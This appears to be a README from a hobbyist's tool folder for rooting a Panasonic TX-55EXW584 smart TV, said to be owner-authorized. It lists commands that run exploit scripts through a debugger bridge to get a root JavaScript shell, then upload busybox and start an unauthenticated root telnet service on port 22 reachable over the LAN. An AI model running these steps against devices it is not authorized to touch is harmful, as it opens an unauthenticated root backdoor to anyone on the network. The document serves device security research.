# live-tools — Panasonic TX-55EXW584 root access

Full write-up: [`../ROOT_EXPLOIT_FINDINGS.md`](../ROOT_EXPLOIT_FINDINGS.md).
Owner-authorized work on the TV at `192.168.178.165`.

All Python helpers `sys.path.insert(0,'/tmp')` and import `bridge_client`, so copy them to
`/tmp` and run with `python3 -I`. The scripts assume a debugger bridge is running.

## 1. Root JS shell over the debugger (no network listener)

```bash
cp rdp.py rdp_bridge.py bridge_client.py rr.py stage2_bridge.js go8.py /tmp/
cd /tmp && AUTO_OK=1 nohup python3 -I /tmp/rdp_bridge.py >/tmp/rdp_bridge.out 2>&1 &
python3 -I /tmp/go8.py          # -> stage2_ok, 1+1 -> 2, then a `root#` chrome-JS prompt
```

Helpers at `root#`: `rd, wr, ap, ls, rm, spawn, info0` (plus full `Components`/`content`).

## 2. Root POSIX shell on TCP 22

One-time: put a static ARMv7 busybox at `/tmp/busybox-arm` (Debian
`busybox-static_1.37.0-6+b9_armhf.deb`, sha256
`0a58280553462be5d8064f510a8abceef2610fb549d82f52027bcfc9cbdf9d1d`).

```bash
cp posix_shell.py posix_finish2.py /tmp/
python3 -I /tmp/posix_shell.py     # upload busybox, copy to /tmp/busybox + /tmp/sh, chmod
python3 -I /tmp/posix_finish2.py   # applets, /tmp/login, telnetd on 22, verify
telnet 192.168.178.165 22          # or: nc 192.168.178.165 22
```

Caveats: unauthenticated root, LAN-wide; `/tmp` is tmpfs so it does not survive a reboot.

## Files

Verified / required:
`rdp.py`, `bridge_client.py`, `rdp_bridge.py`, `go8.py`, `stage2_bridge.js`,
`posix_shell.py`, `posix_finish2.py`, `root_exec.py`, `rr.py`, `readroot.py`.

Pre-existing utilities (kept): `readfiles.py`, `appeval.py`, `screenshot.py`, `nrc.sh`,
`tv_after_reboot.png`.
